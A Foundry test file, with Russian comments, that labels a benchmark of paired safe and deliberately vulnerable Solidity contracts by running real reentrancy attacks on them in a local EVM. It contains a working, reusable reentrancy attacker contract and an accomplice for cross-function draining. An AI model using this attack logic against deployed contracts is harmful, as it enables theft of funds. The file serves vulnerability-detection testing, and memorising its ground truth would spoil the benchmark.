// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

// Истина для корпуса klee_pairs устанавливается исполнением: каждый контракт реально
// атакуется в EVM. Контракт считается уязвимым, если атакующий заканчивает с суммой,
// превышающей вложенное и причитающееся ему по правилам контракта.
// запуск: см. ../run_truth.sh

import "forge-std/Test.sol";
import {Vault as V01s} from "../01_cei_scalar_safe.sol";
import {Vault as V01v} from "../01_cei_scalar_vuln.sol";
import {Vault as V02s} from "../02_cei_mapping_safe.sol";
import {Vault as V02v} from "../02_cei_mapping_vuln.sol";
import {Vault as V03s} from "../03_partial_checked_safe.sol";
import {Vault as V03v} from "../03_partial_unchecked_vuln.sol";
import {Vault as V04s} from "../04_mutex_bool_safe.sol";
import {Vault as V04v} from "../04_mutex_bool_vuln.sol";
import {Vault as V05s} from "../05_mutex_status_safe.sol";
import {Vault as V05v} from "../05_mutex_status_vuln.sol";
import {Vault as V06s} from "../06_mutex_modifier_safe.sol";
import {Vault as V06v} from "../06_mutex_modifier_vuln.sol";
import {Vault as V07s} from "../07_cross_function_safe.sol";
import {Vault as V07v} from "../07_cross_function_vuln.sol";
import {Payroll as V08s} from "../08_pull_payment_safe.sol";
import {Auction as V09s} from "../09_auction_refund_safe.sol";
import {Auction as V09v} from "../09_auction_refund_vuln.sol";
import {Airdrop as V10s} from "../10_claim_once_safe.sol";
import {Airdrop as V10v} from "../10_claim_once_vuln.sol";
import {Shop as V11s} from "../11_refund_excess_safe.sol";
import {Pinger as V12s, IHook} from "../12_zero_value_hook_safe.sol";
import {Vault as V13s} from "../13_unrelated_effect_safe.sol";
import {Vault as V14s} from "../14_struct_cei_safe.sol";
import {Vault as V14v} from "../14_struct_cei_vuln.sol";
import {Vault as V15s} from "../15_inherited_guard_safe.sol";
import {Vault as V16s} from "../16_transfer_stipend_safe.sol";
import {Treasury as V17s} from "../17_owner_only_safe.sol";
import {Fees as V18s} from "../18_trusted_recipient_safe.sol";
import {Escrow as V19s, IRegistry} from "../19_external_flag_safe.sol";

// атакующий: выполняет подготовительный вызов и вход, а при получении управления
// (перевод ETH или вызов любого метода) повторяет заданный вызов, пока не исчерпана глубина
contract Reenterer {
    address public target;
    bytes public again;
    uint256 public againValue;
    uint256 public left;

    function go(address t, bytes memory prep, uint256 prepValue, bytes memory entry,
                uint256 entryValue, bytes memory again_, uint256 againValue_, uint256 depth)
        external
    {
        target = t; again = again_; againValue = againValue_; left = 0;
        if (prep.length > 0) { (bool p,) = t.call{value: prepValue}(prep); require(p, "prep"); }
        left = depth;
        (bool ok,) = t.call{value: entryValue}(entry);
        ok;   // неудача входа — законный исход: значит, атака не прошла
    }

    fallback() external payable {
        if (left > 0 && address(this).balance >= againValue) {
            left -= 1;
            (bool ok,) = target.call{value: againValue}(again);
            ok;
        }
    }
}

// сообщник для межфункциональной атаки: получает переведённый баланс и выводит его
contract Accomplice {
    function pull(address vault) external { (bool ok,) = vault.call(abi.encodeWithSignature("withdraw()")); ok; }
    function give(address to) external { payable(to).transfer(address(this).balance); }
    receive() external payable {}
}

// настоящий внешний реестр для 19: флаг выставляется первым вызовом mark()
contract Registry is IRegistry {
    bool public done;
    function mark() external { done = true; }
}

contract GroundTruth is Test {
    uint256 constant STAKE = 1 ether;      // у атакующего на старте
    uint256 constant POOL = 10 ether;      // чужие средства в контракте
    bytes constant W = abi.encodeWithSignature("withdraw()");
    bytes constant DEP = abi.encodeWithSignature("deposit()");
    Reenterer att;

    function setUp() public {
        att = new Reenterer();
        vm.deal(address(att), STAKE);
    }

    // прибыль атакующего сверх вложенного и причитающегося
    function gain(uint256 entitled) internal view returns (bool) {
        return address(att).balance > STAKE + entitled;
    }

    // типовой сейф: deposit() + withdraw(), чужие средства внесены другим пользователем
    function vault(address v) internal returns (bool) {
        address other = address(0xA11CE);
        vm.deal(other, POOL);
        vm.prank(other);
        (bool ok,) = v.call{value: POOL}(DEP);
        require(ok, "pool");
        att.go(v, DEP, STAKE, W, 0, W, 0, 3);
        return gain(0);
    }

    // скалярный баланс общий для всех вкладчиков, поэтому чужие средства кладутся мимо
    // учёта: проверяется именно повторная выплата — больше, чем числилось на счёте
    function scalar(address v) internal returns (bool) {
        vm.deal(v, POOL);
        att.go(v, DEP, STAKE, W, 0, W, 0, 3);
        return gain(0);
    }
    function test_01_safe() public { assertFalse(scalar(address(new V01s()))); }
    function test_01_vuln() public { assertTrue(scalar(address(new V01v()))); }
    function test_02_safe() public { assertFalse(vault(address(new V02s()))); }
    function test_02_vuln() public { assertTrue(vault(address(new V02v()))); }
    function partial_(address v) internal returns (bool) {
        vm.deal(v, POOL);
        bytes memory w = abi.encodeWithSignature("withdraw(uint256)", STAKE);
        att.go(v, DEP, STAKE, w, 0, w, 0, 3);
        return gain(0);
    }
    function test_03_safe() public { assertFalse(partial_(address(new V03s()))); }
    function test_03_vuln() public { assertTrue(partial_(address(new V03v()))); }
    function test_04_safe() public { assertFalse(vault(address(new V04s()))); }
    function test_04_vuln() public { assertTrue(vault(address(new V04v()))); }
    function test_05_safe() public { assertFalse(vault(address(new V05s()))); }
    function test_05_vuln() public { assertTrue(vault(address(new V05v()))); }
    function test_06_safe() public { assertFalse(vault(address(new V06s()))); }
    function test_06_vuln() public { assertTrue(vault(address(new V06v()))); }

    // межфункциональная атака: из callback баланс переводится сообщнику через move()
    function cross(address v) internal returns (bool) {
        vm.deal(v, POOL);
        Accomplice acc = new Accomplice();
        bytes memory mv = abi.encodeWithSignature("move(address,uint256)", address(acc), STAKE);
        att.go(v, DEP, STAKE, W, 0, mv, 0, 1);
        acc.pull(v);
        acc.give(address(att));
        return gain(0);
    }
    function test_07_safe() public { assertFalse(cross(address(new V07s()))); }
    function test_07_vuln() public { assertTrue(cross(address(new V07v()))); }

    function test_08_safe() public {
        V08s v = new V08s();
        v.fund{value: 1 ether}(address(att));            // атакующему причитается 1 ETH
        v.fund{value: POOL}(address(0xB0B));
        bytes memory c = abi.encodeWithSignature("claim()");
        att.go(address(v), "", 0, c, 0, c, 0, 3);
        assertFalse(gain(1 ether));
    }

    function auction(address v) internal returns (bool) {
        vm.deal(v, POOL);
        vm.deal(address(att), 3 ether);
        bytes memory b = abi.encodeWithSignature("makeBid()");
        att.go(v, b, 2 ether, b, 0.5 ether, b, 0.2 ether, 3);
        return address(att).balance > 3 ether;
    }
    function test_09_safe() public { assertFalse(auction(address(new V09s()))); }
    function test_09_vuln() public { assertTrue(auction(address(new V09v()))); }

    function airdrop(address v) internal returns (bool) {
        vm.deal(v, POOL);
        bytes memory c = abi.encodeWithSignature("claim()");
        att.go(v, "", 0, c, 0, c, 0, 3);
        return gain(1 ether);                             // одна награда положена каждому
    }
    function test_10_safe() public { assertFalse(airdrop(address(new V10s()))); }
    function test_10_vuln() public { assertTrue(airdrop(address(new V10v()))); }

    function test_11_safe() public {
        V11s v = new V11s();
        vm.deal(address(v), POOL);
        vm.deal(address(att), 5 ether);
        bytes memory b = abi.encodeWithSignature("buy()");
        att.go(address(v), "", 0, b, 3 ether, b, 1 ether, 3);
        assertFalse(address(att).balance > 5 ether);
    }

    function test_12_safe() public {
        V12s v = new V12s(IHook(address(att)));
        bytes memory p = abi.encodeWithSignature("ping()");
        att.go(address(v), "", 0, p, 0, p, 0, 3);
        assertFalse(gain(0));
    }

    function test_13_safe() public { assertFalse(vault(address(new V13s()))); }
    function test_14_safe() public { assertFalse(vault(address(new V14s()))); }
    function test_14_vuln() public { assertTrue(vault(address(new V14v()))); }
    function test_15_safe() public { assertFalse(vault(address(new V15s()))); }
    function test_16_safe() public { assertFalse(vault(address(new V16s()))); }

    function test_17_safe() public {
        V17s v = new V17s();                              // владелец — этот тест, не атакующий
        (bool ok,) = address(v).call{value: POOL}("");
        require(ok);
        bytes memory s = abi.encodeWithSignature("sweep()");
        att.go(address(v), "", 0, s, 0, s, 0, 3);
        assertFalse(gain(0));
    }

    function test_18_safe() public {
        V18s v = new V18s(address(0xBEEF));
        (bool ok,) = address(v).call{value: POOL}("");
        require(ok);
        bytes memory p = abi.encodeWithSignature("payout()");
        att.go(address(v), "", 0, p, 0, p, 0, 3);
        assertFalse(gain(0));
    }

    function test_19_safe() public {
        V19s v = new V19s{value: 1 ether}(new Registry(), address(att));
        vm.deal(address(v), 1 ether + POOL);              // в контракте есть и чужие средства
        bytes memory r = abi.encodeWithSignature("release()");
        att.go(address(v), "", 0, r, 0, r, 0, 3);
        assertFalse(gain(1 ether));                       // получателю положена сумма депозита
    }
}
